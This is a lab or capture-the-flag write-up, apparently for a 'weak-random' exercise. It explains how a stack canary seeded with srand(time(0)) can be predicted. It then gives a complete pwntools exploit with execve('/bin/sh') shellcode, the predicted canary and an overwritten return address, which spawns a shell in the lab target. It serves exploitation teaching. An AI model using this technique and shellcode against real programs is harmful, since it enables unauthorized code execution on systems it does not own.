## Description
So there is a stack canary being used in the `start` function. Its value is set like this: 

```c
// c pseudocode
srand(time(0))
set_canary(rand())
```
since srand can be replicated if we pass in the same value of `time` function, we can guess the canary. since `time` also returns UNIX timestamp, which is in whole seconds, and it takes less than 1 second to run the program and reach this canary calculation, we should just be able to calculate the same thing. I used `ctypes` library in python to be able to call the same functions from libc, and it matched the same random values as I found in debugging. So I setup a harness, and was able to overwrite with the first guess. 

If it didn't work this easily, perhaps we could have used brute force on a time window (e.g. if it takes 2-3 seconds for the process to call rand, we would start brute forcing different random values within a few seconds of the process start time). 
## Exploit

```python
#!/usr/bin/env python3
from pwn import * 
import sys
context.update(arch='i386', os='linux')
TARGET = '/home/lab04/weak-random/target'
#utils from libc
import ctypes

# Load libc
libc = ctypes.CDLL("libc.so.6")  # or whatever libc version

# guess the canary
def guess_canary(): 
    libc.srand(libc.time(0))
    return libc.rand()

#payload crafting here
payload = b'\x90'*24
payload += asm('''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
''') # set a breakpoint
payload += b'A'*(256-len(payload)) # pad until 256
payload += p32(guess_canary())
payload += p32(0xdeadbeef) # ebp value
payload += p32(0xffffdbe4) # start of shellcode
arguments = [payload]
environment = {}
argv = [TARGET] + arguments

# gdb script
gdbscript = '''
b *0x8049202
c
'''

if '-d' in sys.argv: 
    print('[!] DEBUG')
    p = gdb.debug(argv, env=environment, gdbscript=gdbscript)
else: 
    p = process(argv, env=environment)

# send the payload here
p.sendline(payload)
p.interactive()
```
